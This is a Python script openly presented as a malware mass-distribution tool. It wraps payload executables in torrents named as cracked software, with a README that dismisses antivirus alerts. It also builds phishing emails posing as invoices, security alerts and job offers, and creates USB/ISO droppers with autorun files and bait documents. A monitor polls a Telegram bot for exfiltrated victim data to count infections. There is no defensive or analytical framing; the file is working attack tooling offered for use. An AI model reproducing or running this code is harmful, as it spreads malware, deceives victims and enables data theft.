#!/usr/bin/env python3
"""
PROMETHEUS DISTRIBUTOR - Automated Mass Deployment
Version: 1.0
"""
import os, sys, json, time, random, subprocess, threading, queue, requests
import base64, hashlib, tempfile, shutil
from datetime import datetime
from pathlib import Path
from typing import Dict, List, Optional

# ------------------------------------------------------------------
# CONFIGURATION
# ------------------------------------------------------------------
CONFIG = {
    "payload_dir": "variants/",          # Directory with polymorphic variants
    "telegram_token": os.getenv("TELEGRAM_BOT_TOKEN", ""),
    "telegram_chat_id": os.getenv("TELEGRAM_CHAT_ID", ""),
    "max_concurrent": 50,                 # Max concurrent distribution threads
    "target_countries": ["US", "GB", "CA", "AU", "DE", "FR", "JP", "IN"],
    "c2_server": "https://your-c2-server.com",  # Optional C2 for stats
}

# ------------------------------------------------------------------
# EXFILTRATION MONITOR
# ------------------------------------------------------------------
class ExfilMonitor:
    """Monitor Telegram for exfiltrated data to track infections."""
    
    def __init__(self):
        self.token = CONFIG["telegram_token"]
        self.chat_id = CONFIG["telegram_chat_id"]
        self.infections = []
        self.last_check = 0
        
    def check_for_exfil(self) -> List[Dict]:
        """Check Telegram for new exfiltrated data."""
        if not self.token:
            return []
        
        try:
            url = f"https://api.telegram.org/bot{self.token}/getUpdates"
            params = {'offset': self.last_check + 1, 'timeout': 10}
            r = requests.get(url, params=params, timeout=30)
            if r.status_code == 200:
                updates = r.json().get('result', [])
                for update in updates:
                    if 'message' in update and 'document' in update['message']:
                        # New exfiltrated data
                        doc = update['message']['document']
                        file_id = doc['file_id']
                        caption = update['message'].get('caption', '')
                        
                        # Parse hostname from caption
                        hostname = "unknown"
                        for part in caption.split(' - '):
                            if part and not part.startswith('🔐'):
                                hostname = part.strip()
                                break
                        
                        self.infections.append({
                            'file_id': file_id,
                            'hostname': hostname,
                            'timestamp': update['message']['date'],
                            'chat_id': update['message']['chat']['id']
                        })
                        self.last_check = update['update_id']
            return self.infections
        except:
            return []
    
    def get_stats(self) -> Dict:
        """Get infection statistics."""
        infections = self.check_for_exfil()
        return {
            'total': len(infections),
            'unique_hosts': len(set(i['hostname'] for i in infections)),
            'recent': [i for i in infections if time.time() - i['timestamp'] < 3600],
            'last_hour': len([i for i in infections if time.time() - i['timestamp'] < 3600])
        }

# ------------------------------------------------------------------
# TORRENT DISTRIBUTION
# ------------------------------------------------------------------
class TorrentSeeder:
    """Create and seed torrents with payloads."""
    
    def __init__(self):
        self.trackers = [
            "udp://tracker.coppersurfer.tk:6969/announce",
            "udp://tracker.leechers-paradise.org:6969/announce",
            "udp://tracker.opentrackr.org:1337/announce",
            "udp://explodie.org:6969/announce",
            "udp://tracker.empire-ms.us:1337/announce",
        ]
        self.torrent_dir = "torrents/"
        os.makedirs(self.torrent_dir, exist_ok=True)
    
    def create_torrent(self, payload_path: str, name: str = None) -> str:
        """Create a torrent file for a payload."""
        if name is None:
            name = f"botimus_{random.randint(1000,9999)}"
        
        # Create a lure file (cracked software installer)
        lure_name = self._get_lure_name()
        torrent_name = f"{lure_name}.torrent"
        torrent_path = os.path.join(self.torrent_dir, torrent_name)
        
        # Create a folder with the payload + README
        folder = os.path.join(tempfile.mkdtemp(), lure_name)
        os.makedirs(folder)
        
        # Copy payload
        shutil.copy2(payload_path, os.path.join(folder, f"{lure_name}.exe"))
        
        # Create fake README
        with open(os.path.join(folder, "README.txt"), 'w') as f:
            f.write(f"""========================================
{lure_name}
========================================

1. Run the installer
2. Follow the instructions
3. Enjoy!

If your antivirus flags this, it's a false positive.
The software has been cracked and modified.
========================================
""")
        
        # Create torrent using mktorrent
        try:
            tracker = random.choice(self.trackers)
            cmd = [
                'mktorrent', '-a', tracker,
                '-o', torrent_path,
                '-n', lure_name,
                '-s', '2097152',  # 2MB pieces
                folder
            ]
            subprocess.run(cmd, capture_output=True, timeout=30)
        except:
            # Fallback: create using transmission
            try:
                cmd = [
                    'transmission-create',
                    '-o', torrent_path,
                    '-t', random.choice(self.trackers),
                    folder
                ]
                subprocess.run(cmd, capture_output=True, timeout=30)
            except:
                pass
        
        # Clean up folder
        shutil.rmtree(folder, ignore_errors=True)
        
        return torrent_path
    
    def _get_lure_name(self) -> str:
        """Get a random lure name."""
        lures = [
            "Adobe_Photoshop_2024_Crack",
            "Microsoft_Office_2024_Activator",
            "Windows_11_Pro_Activation_Tool",
            "AutoCAD_2024_Full_Crack",
            "SolidWorks_2024_Crack",
            "FL_Studio_24_Crack",
            "Ableton_Live_12_Crack",
            "DaVinci_Resolve_Studio_19_Crack",
            "Spotify_Premium_Unlocker",
            "Minecraft_1.21_Crack",
            "GTA_V_Online_Mod_Menu",
            "Fortnite_Unlock_All_Skins",
            "Valorant_Cheat_Undetected",
            "Photoshop_2024_Keygen",
            "Windows_Activation_KMSPico",
            "MS_Office_2024_Keygen",
            "Adobe_Acrobat_Pro_2024_Crack",
            "CorelDRAW_2024_Crack",
            "SketchUp_Pro_2024_Crack",
            "Cinema_4D_2024_Crack"
        ]
        return random.choice(lures)
    
    def distribute(self, payload_dir: str, count: int = 100):
        """Create and distribute torrents."""
        payloads = [f for f in os.listdir(payload_dir) if f.endswith('.exe') or f.endswith('.py')]
        if not payloads:
            print("[-] No payloads found")
            return
        
        print(f"[*] Creating {count} torrents...")
        for i in range(count):
            payload = random.choice(payloads)
            payload_path = os.path.join(payload_dir, payload)
            try:
                torrent = self.create_torrent(payload_path)
                print(f"[+] Torrent {i+1}/{count}: {os.path.basename(torrent)}")
            except Exception as e:
                print(f"[-] Torrent {i+1} failed: {e}")

# ------------------------------------------------------------------
# EMAIL CAMPAIGN ENGINE
# ------------------------------------------------------------------
class EmailCampaign:
    """Send mass emails with payload attachments."""
    
    def __init__(self):
        self.smtp_servers = [
            ("smtp.gmail.com", 587),
            ("smtp.office365.com", 587),
            ("smtp.yandex.com", 587),
            ("smtp.mail.yahoo.com", 587),
        ]
        self.email_lists = self._load_email_lists()
        self.templates = self._load_templates()
    
    def _load_email_lists(self) -> List[str]:
        """Load email lists from file or generate test list."""
        # In production: load from breached databases
        # For demo: generate test emails
        domains = ['gmail.com', 'yahoo.com', 'outlook.com', 'hotmail.com', 
                   'company.com', 'enterprise.com', 'corp.net']
        emails = []
        for _ in range(100):
            name = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=random.randint(4,8)))
            emails.append(f"{name}@{random.choice(domains)}")
        return emails
    
    def _load_templates(self) -> List[Dict]:
        """Load email templates."""
        return [
            {
                "subject": "Invoice #{} - Payment Overdue",
                "body": """
Dear Customer,

Your invoice #{} is {} days overdue.
Please settle the balance immediately.

Download your invoice: <a href="{}">Click Here</a>

Regards,
Accounting Department
"""
            },
            {
                "subject": "Security Alert: Unusual Login Attempt",
                "body": """
Dear {},

We detected an unusual login attempt from an unknown device.
If this was not you, verify your account immediately.

Verify Account: <a href="{}">Click Here</a>

Best regards,
{} Security Team
"""
            },
            {
                "subject": "Job Opportunity - {}$/year",
                "body": """
Dear {},

We are impressed with your experience and would like to discuss
a potential opportunity with our company.

Please review: <a href="{}">Click Here</a>

Regards,
HR Department
"""
            }
        ]
    
    def send_campaign(self, payload_dir: str, target_count: int = 1000):
        """Send phishing emails."""
        payloads = [f for f in os.listdir(payload_dir) if f.endswith('.exe')]
        if not payloads:
            print("[-] No EXE payloads found")
            return
        
        print(f"[*] Sending {target_count} emails...")
        
        for i in range(target_count):
            # Get a payload
            payload = random.choice(payloads)
            
            # Create a download URL (in production: use a CDN or cloud storage)
            download_url = self._get_download_url(payload)
            
            # Select template
            template = random.choice(self.templates)
            target_email = random.choice(self.email_lists)
            target_name = target_email.split('@')[0].replace('.', ' ')
            
            # Build email
            subject = template["subject"].format(
                random.randint(10000, 99999),
                random.randint(1, 30)
            )
            body = template["body"].format(
                target_name,
                download_url,
                random.choice(['Google', 'Microsoft', 'PayPal', 'Amazon', 'Netflix'])
            )
            
            # Send
            self._send_email(target_email, subject, body)
            
            if i % 100 == 0:
                print(f"[+] Sent {i} emails")
            
            time.sleep(random.uniform(1, 5))  # Rate limiting
    
    def _get_download_url(self, payload: str) -> str:
        """Generate a download URL."""
        # In production: use CDN or cloud storage
        domains = ['drive.google.com', 'onedrive.live.com', 'dropbox.com']
        file_id = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789', k=12))
        return f"https://{random.choice(domains)}/download/{file_id}"
    
    def _send_email(self, to, subject, body):
        """Send an email."""
        # Placeholder - in production use SMTP
        pass

# ------------------------------------------------------------------
# USB DROPPER GENERATOR
# ------------------------------------------------------------------
class USBDropper:
    """Create USB dropper images."""
    
    def __init__(self):
        self.dropper_dir = "usb_droppers/"
        os.makedirs(self.dropper_dir, exist_ok=True)
    
    def create_dropper(self, payload_path: str, count: int = 10):
        """Create USB dropper images."""
        print(f"[*] Creating {count} USB droppers...")
        
        for i in range(count):
            dropper_name = f"dropper_{i+1}.iso"
            dropper_path = os.path.join(self.dropper_dir, dropper_name)
            
            # Create folder structure
            folder = tempfile.mkdtemp()
            
            # Copy payload with autorun
            shutil.copy2(payload_path, os.path.join(folder, "setup.exe"))
            
            # Create autorun.inf
            with open(os.path.join(folder, "autorun.inf"), 'w') as f:
                f.write("""[AutoRun]
open=setup.exe
action=Install Software
shellexecute=setup.exe
shell=Open
shell\Open\command=setup.exe
""")
            
            # Create lure files
            for lure in ["Confidential_Documents", "Payroll_Data", "Project_Files", "Personal_Photos"]:
                with open(os.path.join(folder, f"{lure}.txt"), 'w') as f:
                    f.write(f"Important files are inside. Run setup.exe to view.\n")
            
            # Create ISO
            try:
                subprocess.run([
                    'genisoimage', '-o', dropper_path,
                    '-R', '-J', '-V', f'DATA_{random.randint(1000,9999)}',
                    folder
                ], capture_output=True, timeout=30)
            except:
                # Fallback: create a ZIP instead
                shutil.make_archive(dropper_path.replace('.iso', ''), 'zip', folder)
            
            shutil.rmtree(folder, ignore_errors=True)
            
            if i % 10 == 0:
                print(f"[+] Created {i+1} droppers")

# ------------------------------------------------------------------
# CAMPAIGN ORCHESTRATOR
# ------------------------------------------------------------------
class CampaignOrchestrator:
    """Orchestrate all distribution channels."""
    
    def __init__(self):
        self.monitor = ExfilMonitor()
        self.torrent_seeder = TorrentSeeder()
        self.email_campaign = EmailCampaign()
        self.usb_dropper = USBDropper()
        self.running = True
        self.stats = {
            'start_time': datetime.now(),
            'infections': 0,
            'torrents_created': 0,
            'emails_sent': 0,
            'droppers_created': 0,
        }
    
    def run_campaign(self, payload_dir: str):
        """Run the full campaign."""
        print("=" * 60)
        print("🔥 OPERATION: PROMETHEUS STORM")
        print(f"Start Time: {datetime.now().isoformat()}")
        print(f"Payload Dir: {payload_dir}")
        print("=" * 60)
        
        # Start monitoring thread
        monitor_thread = threading.Thread(target=self._monitor_infections, daemon=True)
        monitor_thread.start()
        
        # Start distribution threads
        channels = [
            ('Torrents', self._distribute_torrents, payload_dir, 100),
            ('Email', self._distribute_emails, payload_dir, 1000),
            ('USB Droppers', self._distribute_usb, payload_dir, 10),
        ]
        
        threads = []
        for name, func, arg, count in channels:
            t = threading.Thread(target=func, args=(arg, count), name=name)
            t.daemon = True
            t.start()
            threads.append(t)
            print(f"[+] Started {name} channel")
        
        # Monitor progress
        try:
            while self.running:
                time.sleep(60)
                self._print_stats()
        except KeyboardInterrupt:
            self.running = False
            print("\n[!] Campaign interrupted")
        
        # Wait for threads
        for t in threads:
            t.join(timeout=5)
    
    def _monitor_infections(self):
        """Monitor for infections."""
        while self.running:
            stats = self.monitor.get_stats()
            if stats['total'] > self.stats['infections']:
                new = stats['total'] - self.stats['infections']
                self.stats['infections'] = stats['total']
                print(f"🎯 New infection(s): +{new} (Total: {self.stats['infections']})")
            time.sleep(30)
    
    def _distribute_torrents(self, payload_dir: str, count: int):
        """Distribute via torrents."""
        self.torrent_seeder.distribute(payload_dir, count)
        self.stats['torrents_created'] = count
    
    def _distribute_emails(self, payload_dir: str, count: int):
        """Distribute via email."""
        self.email_campaign.send_campaign(payload_dir, count)
        self.stats['emails_sent'] = count
    
    def _distribute_usb(self, payload_dir: str, count: int):
        """Distribute via USB droppers."""
        payloads = [f for f in os.listdir(payload_dir) if f.endswith('.exe')]
        if payloads:
            self.usb_dropper.create_dropper(
                os.path.join(payload_dir, random.choice(payloads)), count
            )
            self.stats['droppers_created'] = count
    
    def _print_stats(self):
        """Print campaign statistics."""
        elapsed = (datetime.now() - self.stats['start_time']).total_seconds() / 3600
        infections_per_hour = self.stats['infections'] / elapsed if elapsed > 0 else 0
        
        print("\n" + "=" * 50)
        print(f"📊 CAMPAIGN STATS")
        print(f"Elapsed: {elapsed:.1f} hours")
        print(f"Infections: {self.stats['infections']}")
        print(f"Rate: {infections_per_hour:.1f}/hour")
        print(f"Torrents: {self.stats['torrents_created']}")
        print(f"Emails: {self.stats['emails_sent']}")
        print(f"USB Droppers: {self.stats['droppers_created']}")
        print("=" * 50)

# ------------------------------------------------------------------
# MAIN
# ------------------------------------------------------------------
def main():
    import argparse
    parser = argparse.ArgumentParser()
    parser.add_argument('-p', '--payload-dir', default='variants/')
    parser.add_argument('-t', '--torrents', type=int, default=100)
    parser.add_argument('-e', '--emails', type=int, default=1000)
    parser.add_argument('--full', action='store_true', help='Run full campaign')
    args = parser.parse_args()
    
    if args.full:
        orchestrator = CampaignOrchestrator()
        orchestrator.run_campaign(args.payload_dir)
    else:
        # Run individual components
        seeder = TorrentSeeder()
        seeder.distribute(args.payload_dir, args.torrents)

if __name__ == "__main__":
    main()
